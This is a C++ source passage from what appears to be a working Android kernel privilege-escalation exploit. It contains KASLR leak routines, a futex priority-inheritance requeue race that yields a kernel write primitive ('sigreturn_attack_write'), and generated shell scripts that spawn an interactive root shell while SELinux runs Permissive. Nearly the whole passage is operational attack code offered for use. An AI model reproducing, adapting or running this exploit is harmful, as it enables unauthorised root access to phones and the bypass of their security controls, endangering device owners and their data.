            store_runtime_state(session.profile, layout);
            pr_success("sigreturn slide=%016zx text_base=%016zx\n",
                       static_cast<size_t>(state().slide),
                       static_cast<size_t>(state().image_base));
            return true;
        }

        pr_warning("sigreturn perf KASLR leak unavailable; using select non-perf chain\n");
        route::SelectLeakResult leak{};
        if (!route::select_stack_leak_kaslr(session, &leak) || !leak.ok ||
            !leak.image_base) {
            pr_error("select non-perf KASLR leak failed\n");
            return false;
        }
        const uintptr_t link_base = static_cast<uintptr_t>(
                session.profile.image_text_base(kernel::KIMAGE_TEXT_BASE));
        state().use_select_primitive = true;
        state().select_mm_hint = leak.mm_hint;
        state().select_helper_pid = leak.helper_pid;
        state().slide = leak.image_base - link_base;
        store_runtime_state(session.profile, layout);
        pr_success("select non-perf slide=%016zx text_base=%016zx\n",
                   static_cast<size_t>(state().slide),
                   static_cast<size_t>(state().image_base));
        return true;
    }

    bool sigreturn_write_handoff(session::ExploitSession &session) {
        (void) session;
        const std::string &log = config::runtime_config_snapshot().ksu_log_path;
        const std::string &home = config::runtime_config_snapshot().home_dir;
        char script[1536];
        int32_t n = 0;
        const bool file_logging = config::runtime_config_snapshot().file_logging;
        if (config::runtime_config_snapshot().interactive_shell) {
            char tag[64];
            snprintf(tag, sizeof(tag), "interactive-root-shell-%d", static_cast<int>(getpid()));
            char domain[128]{};
            const std::string &requested =
                    config::runtime_config_snapshot().shell_domain;
            if (!requested.empty()) {
                bool valid = requested.size() < sizeof(domain);
                for (const char c : requested) {
                    const unsigned char u = static_cast<unsigned char>(c);
                    valid = valid && (isalnum(u) || c == ':' || c == '_' ||
                                      c == '-' || c == '.' || c == ',');
                }
                if (valid) {
                    snprintf(domain, sizeof(domain), "%s", requested.c_str());
                } else {
                    pr_warning("ignoring invalid --shell-domain context\n");
                }
            }
            char domain_def[160]{};
            if (domain[0]) {
                snprintf(domain_def, sizeof(domain_def), "SHELL_DOMAIN='%s'\n", domain);
            }
            const char *shell_line = domain[0]
                    ? "( echo \"$SHELL_DOMAIN\" > /proc/self/attr/current 2>/dev/null; "
                      "exec /system/bin/sh -i )\n"
                    : "/system/bin/sh -i\n";
            if (file_logging) {
                n = snprintf(
                    script, sizeof(script),
                    "#!/system/bin/sh\n"
                    "PATH=/system/bin:/system/xbin:$PATH\n"
                    "HOME_DIR='%s'\n"
                    "LOG='%s'\n"
                    "TAG='%s'\n"
                    "%s"
                    "exec 9>\"$LOG\"\n"
                    "echo \"[*] $TAG start uid=$(id -u) enforce=Permissive\" >&9\n"
                    "chmod 644 \"$LOG\" 2>/dev/null\n"
                    "echo \"[*] interactive root shell; exit restores Enforcing\" >&9\n"
                    "trap 'if /system/bin/setenforce 1; then "
                    "echo \"[*] %s $TAG enforce=Enforcing\" >&9; fi' EXIT\n"
                    "trap 'exit 0' HUP TERM\n"
                    "%s",
                    home.c_str(), log.c_str(), tag, domain_def,
                    session::kSessionDoneMarker, shell_line);
            } else {
                n = snprintf(
                    script, sizeof(script),
                    "#!/system/bin/sh\n"
                    "PATH=/system/bin:/system/xbin:$PATH\n"
                    "%s"
                    "trap '/system/bin/setenforce 1' EXIT\n"
                    "trap 'exit 0' HUP TERM\n"
                    "%s",
                    domain_def, shell_line);
            }
        } else {
            if (file_logging) {
                n = snprintf(
                    script, sizeof(script),
                    "#!/system/bin/sh\n"
                    "PATH=/system/bin:/system/xbin:$PATH\n"
                    "HOME_DIR='%s'\n"
                    "LOG='%s'\n"
                    "if [ -x \"$HOME_DIR/session.sh\" ]; then\n"
                    "  exec \"$HOME_DIR/session.sh\"\n"
                    "fi\n"
                    "exec 9>\"$LOG\"\n"
                    "echo \"[*] session start uid=$(id -u) enforce=Permissive\" >&9\n"
                    "chmod 644 \"$LOG\" 2>/dev/null\n"
                    "if /system/bin/setenforce 1; then\n"
                    "  echo \"[*] %s enforce=Enforcing\" >&9\n"
                    "fi\n",
                    home.c_str(), log.c_str(), session::kSessionDoneMarker);
            } else {
                n = snprintf(
                    script, sizeof(script),
                    "#!/system/bin/sh\n"
                    "PATH=/system/bin:/system/xbin:$PATH\n"
                    "HOME_DIR='%s'\n"
                    "if [ -x \"$HOME_DIR/session.sh\" ]; then\n"
                    "  exec \"$HOME_DIR/session.sh\"\n"
                    "fi\n"
                    "/system/bin/setenforce 1\n",
                    home.c_str());
            }
        }
        if (n <= 0 || static_cast<size_t>(n) >= sizeof(script)) return false;
        config::runtime_config_snapshot().root_script_content.assign(
                script, static_cast<size_t>(n));
        pr_info("sigreturn session script ready bytes=%d\n", n);
        return true;
    }

    void sigreturn_finalize(session::ExploitSession &session) {
        (void) session;
        /* Close every opened ashmem candidate while the holder thread (and
         * its stack-resident fops table) is still alive. Leaving files whose
         * f_op points at the holder stack open across process teardown lets
         * exit_files dereference a freed kernel stack. */
        const int32_t channel = state().channel_fd;
        bool closed_channel = false;
        for (int32_t i = 0; i < state().candidate_count; i++) {
            const int32_t fd = state().candidates[static_cast<size_t>(i)];
            if (fd < 0) continue;
            if (fd == channel) closed_channel = true;
            close(fd);
            state().candidates[static_cast<size_t>(i)] = -1;
        }
        state().candidate_count = 0;
        if (channel >= 0 && !closed_channel) close(channel);
        state().channel_fd = -1;
        /* The holder thread remains parked with the stack table on its kernel
         * stack; no open file references it after the closes above. */
        if (state().use_select_primitive) {
            select_finalize_channel();
        }
    }
} // namespace lsprivilege::route::sigreturn_stack
#endif // !defined(__ANDROID__)

namespace lsprivilege::route {
#if defined(__ANDROID__)
    uintptr_t sigreturn_find_task(pid_t pid) {
        return sigreturn_stack::find_task_by_pid(pid);
    }

    uintptr_t sigreturn_image_address(uint64_t image_offset) {
        return sigreturn_stack::image_alias(image_offset);
    }

    bool sigreturn_is_kernel_address(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

    namespace {
        /* The sigreturn middleware owns its starter because the generic
         * run_main_route_threads must stay byte-identical in the shape gate.
         * This reset mirrors PiRace::reset and adds the same live-worker
         * refusal; the caller turns a refusal or a dirty route into
         * fail_stop_dirty_race, matching the generic entry. */
        void reset_sigreturn_race(race::PiRace &race) {
            if (race.waiter_owner.joinable() || race.owner_owner.joinable() ||
                race.consumer_owner.joinable()) {
                support::fail_stop_dirty_race("sigreturn reset with live PI workers",
                                              EBUSY);
            }
            race.wait_futex = 0;
            race.target_futex = 0;
            race.chain_futex = 0;
            race.waiter_ready.store(0, std::memory_order_relaxed);
            race.waiter_waiting.store(0, std::memory_order_relaxed);
            race.owner_started.store(0, std::memory_order_relaxed);
            race.owner_chain_done.store(0, std::memory_order_relaxed);
            race.owner_stop.store(0, std::memory_order_relaxed);
            race.route_done.store(0, std::memory_order_relaxed);
            race.waiter_tid.store(0, std::memory_order_relaxed);
            race.consumer_go.store(0, std::memory_order_relaxed);
            race.consumer_stop.store(0, std::memory_order_relaxed);
            race.consumer_calls.store(0, std::memory_order_relaxed);
            race.consumer_success.store(0, std::memory_order_relaxed);
            race.consumer_inflight.store(0, std::memory_order_relaxed);
            race.consumer_delay_usec = 0;
            race.main_cpu = config::runtime_config_snapshot().main_cpu;
            race.consumer_cpu = config::runtime_config_snapshot().consumer_cpu;
            race.request = nullptr;
            race.route_status = RouteStatus{.code = ROUTE_RETRYABLE};
        }

        /* Trigger only: PiRace::run() would degrade a channel-reuse write
         * (zero consumer calls) to retryable through outcome_with_counters. */
        RouteStatus trigger_sigreturn_race(race::PiRace &race,
                                           const profile::TargetProfile &profile) {
            while (!race.waiter_waiting.load() || !race.owner_started.load()) {
                usleep(profile.race_state_poll_interval_us());
            }
            usleep(profile.race_setup_settle_us());
            errno = 0;
            (void) support::futex_op(&race.wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                     reinterpret_cast<void *>(1), &race.target_futex, 0);
            struct timespec started {};
            clock_gettime(CLOCK_MONOTONIC, &started);
            const double timeout_ms =
                    static_cast<double>(profile.race_route_done_timeout_ms());
            while (!race.route_done.load()) {
                if (runtime_time::runtime_elapsed_ms(&started) >= timeout_ms) {
                    return RouteStatus{.code = ROUTE_DIRTY_FAILURE,
                                       .step = 21,
                                       .error_number = ETIMEDOUT};
                }
                usleep(profile.race_state_poll_interval_us());
            }
            return race.route_status;
        }

        /* Conservative ceiling for one middleware write. The route itself is
         * bounded by race_route_done_timeout_ms; this covers a join that never
         * returns after the route reported. A dirty race stops the process,
         * exactly like the generic entry, so the ceiling only guards the
         * userspace teardown. */
        constexpr int32_t kStageWatchdogSeconds = 600;
        constexpr int32_t kWatchdogPollMs = 100;

        struct StageWatchdog final {
            std::atomic<int32_t> done{0};
            support::PthreadOwner owner;

            StageWatchdog() noexcept = default;

            ~StageWatchdog() noexcept {
                done.store(1, std::memory_order_relaxed);
                if (owner.joinable()) (void) owner.join();
            }

            static void *run(void *argument) {
                auto *state = static_cast<std::atomic<int32_t> *>(argument);
                constexpr int32_t kSleeps =
                        kStageWatchdogSeconds * (1000 / kWatchdogPollMs);
                for (int32_t i = 0; i < kSleeps; i++) {
                    if (state->load(std::memory_order_relaxed)) return nullptr;
                    usleep(kWatchdogPollMs * 1000);
                }
                if (!state->load(std::memory_order_relaxed)) {
                    support::fail_stop_dirty_race("sigreturn stage watchdog",
                                                  ETIMEDOUT);
                }
                return nullptr;
            }

            [[nodiscard]] bool arm() noexcept {
                return owner.start(run, &done) == 0;
            }
        };
    } // namespace

    Status sigreturn_attack_write(session::ExploitSession &exploit_session,
                                  const memory::WriteRequest &request) {
        if (sigreturn_stack::state().use_select_primitive) {
            if (sigreturn_stack::state().channel_fd < 0 &&
                !sigreturn_stack::select_install_channel()) {
                pr_warning("select channel install failed\n");
                return false;
            }
            if (!sigreturn_stack::select_apply_request(request)) {
                pr_warning("select channel request failed\n");
                return false;
            }
            return true;
        }
        race::PiRace &race = exploit_session.race;
        /* reset_sigreturn_race refuses a live pair and restores every latch;
         * it terminates the process itself instead of returning a half-reset
         * race. */
        reset_sigreturn_race(race);
        race.request = &request;
        StageWatchdog watchdog;
        if (!watchdog.arm()) {
            pr_warning("sigreturn stage watchdog unavailable; no join ceiling\n");
        }
        int32_t error = race.consumer_owner.start(race::consumer_thread, &race);
        if (error == 0) error = race.owner_owner.start(race::owner_thread, &race);
        if (error == 0)
            error = race.waiter_owner.start(sigreturn_stack::sigreturn_waiter_thread,
                                            &race);
        if (error) {
            if (race.route_status.code == ROUTE_DIRTY_FAILURE) {
                support::fail_stop_dirty_race("sigreturn PI worker startup", error);
            }
            pr_warning("sigreturn PI thread creation failed errno=%d\n", error);
            race.consumer_stop.store(1);
            race.owner_stop.store(1);
            if (race.owner_owner.joinable()) (void) race.owner_owner.join();
            if (race.consumer_owner.joinable()) (void) race.consumer_owner.join();
            return false;
        }
        const RouteStatus status = trigger_sigreturn_race(race, exploit_session.profile);
        if (status.code == ROUTE_DIRTY_FAILURE) {
            support::fail_stop_dirty_race("sigreturn route_done deadline",
                                          status.error_number);
        }
        race.consumer_stop.store(1);
        race.owner_stop.store(1);
        const int32_t waiter_error =
                race.waiter_owner.joinable() ? race.waiter_owner.join() : 0;
        const int32_t owner_error =
                race.owner_owner.joinable() ? race.owner_owner.join() : 0;
        const int32_t consumer_error =
                race.consumer_owner.joinable() ? race.consumer_owner.join() : 0;
        const int32_t join_error =
                waiter_error ? waiter_error : (owner_error ? owner_error : consumer_error);
        if (join_error != 0) {
            support::fail_stop_dirty_race("sigreturn PI worker join", join_error);
        }
        return status.code == ROUTE_OK;
    }

#else
    Status sigreturn_attack_write(session::ExploitSession &,
                                  const memory::WriteRequest &) {
        return false;
    }

    uintptr_t sigreturn_image_address(uint64_t) { return 0; }

    uintptr_t sigreturn_find_task(pid_t) { return 0; }

    bool sigreturn_is_kernel_address(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

#endif
} // namespace lsprivilege::route
